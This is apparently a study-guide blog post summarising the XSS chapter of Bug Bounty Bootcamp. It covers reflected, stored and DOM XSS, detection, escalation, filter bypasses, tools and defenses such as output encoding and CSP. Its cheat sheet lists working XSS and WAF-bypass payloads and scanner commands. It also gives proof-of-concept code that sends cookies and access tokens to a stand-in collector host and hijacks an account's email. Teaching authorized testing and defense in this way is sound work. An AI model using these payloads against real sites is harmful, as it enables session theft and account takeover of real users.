---
mermaid: true
title: "Bug Bounty Bootcamp: Part 6 - Cross-Site Scripting (XSS)"
date: 2026-12-20 09:00:00 +0200
categories: [Cyber Security, Web Security]
tags: [bug-bounty, bug-bounty-bootcamp, xss, cross-site-scripting, web-security, csp, dom-xss, vickie-li]
description: "Running your JavaScript in someone else's browser. A study guide built from Chapter 6 of Vickie Li's Bug Bounty Bootcamp: what XSS is and why it matters, the three types — reflected, stored and DOM-based — how to find and confirm injection points, escalate impact to account takeover, bypass filters and WAFs, and the defenses (output encoding, CSP) that actually stop it. Expanded with diagrams, extra sources and hands-on practice."
image:
  path: /assets/images/posts/bug-bounty-bootcamp/part-6-cover.png
  alt: "Bug Bounty Bootcamp Part 6 - Cross-Site Scripting (XSS)"
series: "Bug Bounty Bootcamp"
toc: true
---

**Cross-Site Scripting (XSS)** is the vulnerability that makes web hacking click for most people: you submit a bit of text, and it becomes *code* that runs in another user's browser, inside their session, with all their permissions. This part covers what XSS is, the three flavors — **reflected, stored, DOM-based** — how to find injection points and confirm execution, how to escalate a popup into real impact, and how to get past filters, encoding and WAFs. It closes with the defenses that genuinely work.

---

> **About this series.** I bought my own copy of *Bug Bounty Bootcamp* by Vickie Li (No Starch Press) and wrote these notes in my own words while studying it — a free, independent summary I'm sharing in the hope it helps someone getting into bug bounty. It is **not** a substitute for the book, which goes much deeper: if these notes help you, [buy a copy](https://nostarch.com/bug-bounty-bootcamp) and support the author. Everything here is for education and **authorized** testing only — test only systems you own or have explicit permission to test.
{: .prompt-info }

## Key Takeaways

- XSS lets an attacker **execute JavaScript in a victim's browser** in the context of a vulnerable site — reading their data and acting as them.
- There are three types: **reflected** (payload echoed from the request), **stored** (payload saved and served to others), and **DOM-based** (sink reached entirely in client-side JS).
- **Stored XSS is usually the most severe** — it fires automatically for every user who views the poisoned content.
- Find it by injecting markers into every input that reaches output, then checking **where and in what context** they land (HTML, attribute, script, URL).
- **Escalate past `alert(1)`**: steal session cookies/tokens, perform actions as the victim, or chain to full **account takeover**.
- Defenses that work: **context-aware output encoding**, framework auto-escaping, a strong **Content-Security-Policy**, and `HttpOnly` cookies.

---

## What is XSS, and why does it matter?

An XSS vulnerability exists when an application takes attacker-controlled input and includes it in a page **without properly neutralizing it**, so the browser interprets it as executable code instead of inert data. Because that code runs in the victim's browser under the site's origin, it can do anything the victim can: read the DOM and cookies, call the site's APIs with the victim's session, scrape private data, and modify the page.

```mermaid
flowchart LR
    A["Attacker input<br/>(script payload)"] --> APP["App reflects/stores<br/>without encoding"]
    APP --> V["Victim's browser<br/>renders it as code"]
    V --> X["JS runs in victim's<br/>session + origin"]
    X --> I["Steal data, act as victim,<br/>account takeover"]
```

> **Why `alert(1)` is only the beginning.** Popping an alert box proves the browser executed your script. It's a confirmation, not an impact. The report that pays describes what that execution *lets you do* — exfiltrate a session, change an email, drain an account.
{: .prompt-info }

---

## What are the three types of XSS?

```mermaid
flowchart TD
    subgraph R["Reflected"]
        R1["Payload in request"] --> R2["Echoed in immediate response"]
    end
    subgraph S["Stored"]
        S1["Payload saved on server"] --> S2["Served to every viewer"]
    end
    subgraph D["DOM-based"]
        D1["Payload read by client JS"] --> D2["Written to a dangerous sink"]
    end
```

| Type | Where the payload lives | Trigger | Typical severity |
| --- | --- | --- | --- |
| **Reflected** | In the request (URL/param/body), echoed in the response | Victim opens a crafted link | Medium–High |
| **Stored** | Saved server-side (comment, profile, message) | Any user views the content | **High–Critical** |
| **DOM-based** | Never leaves the client; JS reads a source and writes a sink | Depends on the source (URL, `postMessage`) | Medium–High |

**Reflected** XSS requires luring the victim to a malicious URL. **Stored** XSS is more dangerous because it persists and fires for everyone who views the poisoned data — no lure needed. **DOM-based** XSS happens entirely in the browser: vulnerable JavaScript reads a **source** (like `location.hash`) and passes it to a dangerous **sink** (like `innerHTML` or `eval`) without sanitizing — the server may never even see the payload.

---

## How do you find XSS?

Systematically test every place input can reach output. Inject a unique, harmless marker (e.g. `xss7391`) into each parameter, header, and form field, then search the response for it and note the **context** it lands in — that context dictates the payload.

```mermaid
flowchart LR
    M["Inject unique marker<br/>into every input"] --> F["Find it in the response"]
    F --> CTX{"What context?"}
    CTX -->|"HTML body"| H["&lt;script&gt; / event handler"]
    CTX -->|"Attribute"| A["Break out with quote + handler"]
    CTX -->|"Inside &lt;script&gt;"| J["Break out of string/JS"]
    CTX -->|"URL / href"| U["javascript: scheme"]
    H --> C["Confirm execution"]
    A --> C
    J --> C
    U --> C
```

- **HTML body context** → try `<script>alert(1)</script>` or, when `<script>` is filtered, an event handler on another tag: `<img src=x onerror=alert(1)>`, `<svg onload=alert(1)>`.
- **Attribute context** (your marker lands inside `value="..."`) → break out: `"><img src=x onerror=alert(1)>` or inject an event handler: `" onmouseover="alert(1)`.
- **Inside a `<script>` block** → terminate the string/statement: `';alert(1)//`.
- **URL/`href` context** → `javascript:alert(1)`.

For **DOM XSS**, read the client-side JavaScript: trace **sources** (`location`, `document.URL`, `document.referrer`, `window.name`, `postMessage` data) to **sinks** (`innerHTML`, `outerHTML`, `document.write`, `eval`, `setTimeout`, jQuery `.html()`). Burp's DOM Invader and browser DevTools make this far faster than reading minified bundles by hand.

---

## How do you escalate XSS impact?

A confirmed XSS is a code-execution primitive in the victim's browser. Turn it into impact:

- **Session/token theft** — if cookies aren't `HttpOnly`, read `document.cookie` and exfiltrate; otherwise steal tokens from `localStorage` or in-page variables, or call authenticated APIs directly.
- **Act as the victim** — use the victim's session to perform state-changing requests: change their email, add an attacker SSH key, transfer funds, grant yourself a role.
- **Account takeover chains** — read a CSRF token from the page, then submit the "change email + password" flow; or pull an API key the app renders client-side.
- **Spread it** — stored XSS in a shared surface (support ticket, profile) can hit staff/admins, escalating to internal tools.

```mermaid
flowchart LR
    XSS["Confirmed XSS"] --> READ["Read DOM / cookies / tokens"]
    READ --> ACT["Call authenticated APIs as victim"]
    ACT --> ATO["Change email/password -> ATO"]
    XSS --> WORM["Stored: self-propagate to admins"]
```

> **Report the realistic impact, safely.** Demonstrate the chain against *your own* test accounts, exfiltrate only to a server you control, and never target real users. A clean PoC that shows cookie theft or an email change to your own account proves severity without harming anyone.
{: .prompt-tip }

---

## How do you bypass filters and WAFs?

Many apps apply partial defenses that you can route around. Common techniques:

| Obstacle | Bypass idea |
| --- | --- |
| `<script>` keyword blocked | Use other tags/handlers: `<img onerror>`, `<svg onload>`, `<body onload>` |
| Case-sensitive filter | Mix case: `<ScRiPt>`, `oNeRRoR` |
| Parentheses blocked | `alert`<code>&#96;1&#96;</code> (template literals), `onerror=alert;throw 1` |
| Quotes stripped | Use backticks, or payloads that need no quotes |
| Keyword `javascript:` filtered | Encode: `javascript&#58;`, whitespace/newlines inside the scheme |
| Output HTML-encoded once | Look for double-decoding, or an attribute/JS context where encoding differs |
| WAF signature matching | Fragment/encode, use less common vectors, rely on DOM sinks the WAF never sees |

The key insight: filters usually guard **one context or one keyword**. Find the context where their encoding or blocklist doesn't apply — a different sink, a different tag, a different encoding layer.

> **Encoding is context-specific.** HTML encoding stops HTML-context XSS but does nothing inside a `javascript:` URL or an unquoted attribute. When you see a marker survive encoded in one place, check whether the same value is reused raw somewhere else on the page.
{: .prompt-info }

---

## How is XSS prevented?

```mermaid
flowchart TD
    IN["Untrusted input"] --> ENC["Context-aware output encoding<br/>(HTML / attr / JS / URL)"]
    ENC --> SAFE["Rendered as data, not code"]
    IN --> FW["Framework auto-escaping<br/>(React, Angular templates)"]
    SAFE --> CSP["Content-Security-Policy<br/>(block inline + unknown origins)"]
    CSP --> COOK["HttpOnly cookies<br/>(cookie theft blocked)"]
```

- **Context-aware output encoding** is the core fix: encode data for the exact context it's placed in (HTML body, attribute, JS, URL) so it's always treated as text.
- **Use the framework's escaping** and avoid dangerous sinks — in React, steer clear of `dangerouslySetInnerHTML`; sanitize any HTML you must render with a vetted library like **DOMPurify**.
- **Content-Security-Policy** reduces impact: disallow inline scripts and restrict script origins so even an injected tag can't run or exfiltrate easily.
- **`HttpOnly` cookies** keep session cookies out of reach of `document.cookie`, blunting the most common theft path.

---

## Tools of the Trade

| Tool | Role | Notes |
| --- | --- | --- |
| **Burp Suite** (Repeater/Intruder) | Manual probing, context testing | The core workbench; mark injection points |
| **Burp DOM Invader** | DOM-XSS source→sink tracing | Automates the hard part of DOM XSS |
| **dalfox** | Fast automated XSS scanner | Parameter analysis, blind XSS, DOM checks |
| **XSStrike** | Payload crafting + WAF-aware fuzzing | Context-aware payload generation |
| **kxss / Gxss** | Reflection finder | Flags which params reflect unsanitized chars |
| **knoxss** | Advanced reflected/stored/DOM | Paid, strong at tricky contexts |
| **BXSS / XSS Hunter-style collectors** | Blind XSS callbacks | Catches stored XSS that fires in admin panels |
| **arjun** | Hidden-parameter discovery | More params = more reflection points |
| **DOMPurify** | (Defender) sanitizer | What you recommend as the fix |

```mermaid
flowchart LR
    U["URLs + params (recon)"] --> KX["kxss/Gxss: which params reflect?"]
    KX --> DX["dalfox / XSStrike: fuzz contexts"]
    DX --> HIT{"Executes?"}
    HIT -->|"Reflected/Stored"| MAN["Burp Repeater: craft real payload"]
    HIT -->|"DOM only"| DI["Burp DOM Invader: trace sink"]
    MAN --> BLIND["Add blind-XSS beacon for admin surfaces"]
    DI --> MAN
    BLIND --> IMPACT["Prove impact: cookie/token/ATO"]
```

> **Automate reflection, hand-craft impact.** Let `kxss`/`dalfox` tell you *where* input reflects and in what context; then switch to Repeater to build the real exploitation chain. Scanners confirm execution — they rarely write a clean account-takeover PoC for you.
{: .prompt-tip }

---

## Command & Payload Cheat Sheet

```bash
# Find reflecting parameters across a URL list
cat urls.txt | kxss                       # flags unfiltered reflected chars " ' < > etc.
cat urls.txt | Gxss -c 50 -o reflected.txt

# Automated scan on a single param
dalfox url "https://target/search?q=FUZZ" --deep-domxss --blind https://your.collab
echo "https://target/search?q=FUZZ" | dalfox pipe
```

Context-based payloads (pick to match where your marker lands):

```html
<!-- HTML body -->
<script>alert(document.domain)</script>
<img src=x onerror=alert(document.domain)>
<svg onload=alert(document.domain)>

<!-- Attribute (break out of value="...") -->
"><svg onload=alert(1)>
" autofocus onfocus=alert(1) x="

<!-- Inside a <script> string -->
';alert(1)//
</script><svg onload=alert(1)>

<!-- href / URL context -->
javascript:alert(1)

<!-- Filter bypasses: no <script>, no parentheses -->
<img src=x onerror="alert`1`">
<svg onload=alert&lpar;1&rpar;>
<x onclick=alert(1) id=x tabindex=1>
```

Impact PoCs (demonstrate on **your own** accounts, exfiltrate to **your** collector):

```js
// Cookie theft (non-HttpOnly)
new Image().src='https://your.collab/c?'+encodeURIComponent(document.cookie);

// Token from storage
fetch('https://your.collab/t?'+localStorage.getItem('access_token'));

// Act as victim: read CSRF token then change email
fetch('/account',{credentials:'include'}).then(r=>r.text()).then(h=>{
  const t=h.match(/csrf"\s*value="([^"]+)/)[1];
  fetch('/account/email',{method:'POST',credentials:'include',
    headers:{'Content-Type':'application/x-www-form-urlencoded'},
    body:'csrf='+t+'&email=attacker@yourdomain.test'});
});
```

---

## Good Practice and Common Pitfalls

- **Always identify the context first.** The same marker needs a different payload in HTML vs attribute vs script vs URL — guessing wastes time.
- **Prefer stored and DOM sinks for impact.** Reflected needs a victim to click; stored and some DOM cases fire automatically.
- **Don't stop at `alert(1)`.** Build the chain to a concrete, safe impact before you report, and spell it out.
- **Test headers and non-obvious inputs** — `User-Agent`, `Referer`, search filters, error messages and JSON responses rendered client-side.
- **Beware self-XSS.** A payload that only runs in *your own* session (e.g. requires pasting into your own console) usually isn't a valid finding unless you can make another user trigger it.
- **Keep PoCs ethical** — your own accounts, your own collector, never real users' data.

---

## Hands-On Practice

- Work through PortSwigger Academy's **reflected, stored and DOM XSS** labs, identifying the context before crafting each payload.
- Take one reflected finding and write a PoC that **exfiltrates a cookie** to a server you control (e.g. a Burp Collaborator or your own listener).
- Use Burp's **DOM Invader** on a SPA to trace a `location.hash` source into an `innerHTML` sink.
- Build a small **filter bypass** exercise: block `<script>` and parentheses, then land execution with an event handler and template literals.
- Add a strict **CSP** to a test page and observe which of your payloads stop working.

---

## Frequently Asked Questions

**What's the difference between reflected, stored, and DOM-based XSS?**  
Reflected XSS echoes your payload straight back in the response to a crafted request, so you must lure a victim to a malicious link. Stored XSS saves your payload on the server (in a comment, profile, or message) and serves it to everyone who views that content, firing automatically — usually the most severe. DOM-based XSS never involves the server reflecting anything: vulnerable client-side JavaScript reads an attacker-influenced source and writes it into a dangerous sink in the browser.

**Why isn't `alert(1)` enough for a good report?**  
Because it only proves the browser executed your script; it doesn't show harm. Triagers and programs reward demonstrated impact — stealing a session, calling APIs as the victim, or taking over an account. Treat `alert(1)` as the confirmation step, then build and describe a realistic exploitation chain (safely, against your own accounts) so the severity is clear.

**How do I get past an XSS filter or WAF?**  
Filters usually block a specific keyword or protect a single context. Switch tags or event handlers when `<script>` is blocked (`<img onerror>`, `<svg onload>`), mix case, use template literals or `throw` to avoid parentheses, apply the encoding appropriate to the exact context, and prefer DOM sinks a server-side WAF never inspects. The winning move is finding the context where their defense doesn't apply.

**Does a framework like React make me safe from XSS?**  
Mostly, for the default path: React and similar frameworks escape values rendered in templates. But they have escape hatches — `dangerouslySetInnerHTML`, direct DOM manipulation, injecting into `href`/`src` with user data, or rendering unsanitized HTML — that reintroduce XSS. Auto-escaping reduces the surface; it doesn't eliminate it, so audit any place the app deliberately renders raw markup.

**What actually prevents XSS?**  
Context-aware output encoding is the foundation: encode data for the specific context it lands in so it's always data, never code. Layer on framework auto-escaping, a strong Content-Security-Policy that blocks inline scripts and unknown origins, sanitization of any HTML you must render (e.g. DOMPurify), and `HttpOnly` cookies so an injected script can't read sessions. No single control is perfect, so defense in depth matters.

---

## Related

- **[Part 5: Web Hacking Reconnaissance](/posts/bug-bounty-bootcamp-part-5-web-hacking-reconnaissance/)** — how to find the inputs and endpoints you'll test for XSS.
- **[Part 4: Environment Setup and Burp](/posts/bug-bounty-bootcamp-part-4-environment-and-burp/)** — Repeater and the proxy you'll use to probe injection points.
- **[Part 7: Open Redirects](/posts/bug-bounty-bootcamp-part-7-open-redirects/)** — a simpler injection class that often chains with XSS and OAuth theft.

---

## References

* [Bug Bounty Bootcamp — Vickie Li (No Starch Press)](https://nostarch.com/bug-bounty-bootcamp) — the book this series is built from.
* [HackTricks — XSS (Cross-Site Scripting)](https://book.hacktricks.xyz/pentesting-web/xss-cross-site-scripting) — exhaustive payloads and contexts.
* [PayloadsAllTheThings — XSS Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection)
* [Google XSS Game](https://xss-game.appspot.com/) — hands-on practice.
* [HackerOne Hacktivity](https://hackerone.com/hacktivity) — thousands of disclosed XSS reports to learn from.
* [OWASP Cross Site Scripting (XSS)](https://owasp.org/www-community/attacks/xss/) · [OWASP XSS Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
* [PortSwigger — Cross-site scripting](https://portswigger.net/web-security/cross-site-scripting) · [DOM-based XSS](https://portswigger.net/web-security/cross-site-scripting/dom-based)
* [PortSwigger XSS cheat sheet](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet)
* [MDN — Content Security Policy (CSP)](https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP) · [DOMPurify](https://github.com/cure53/DOMPurify)

---

With a code-execution primitive in the attacker's toolkit, the next parts look at bugs that abuse trust and navigation rather than injection. First is **Open Redirects** — deceptively minor on its own, but a reliable building block for phishing and for stealing OAuth tokens.
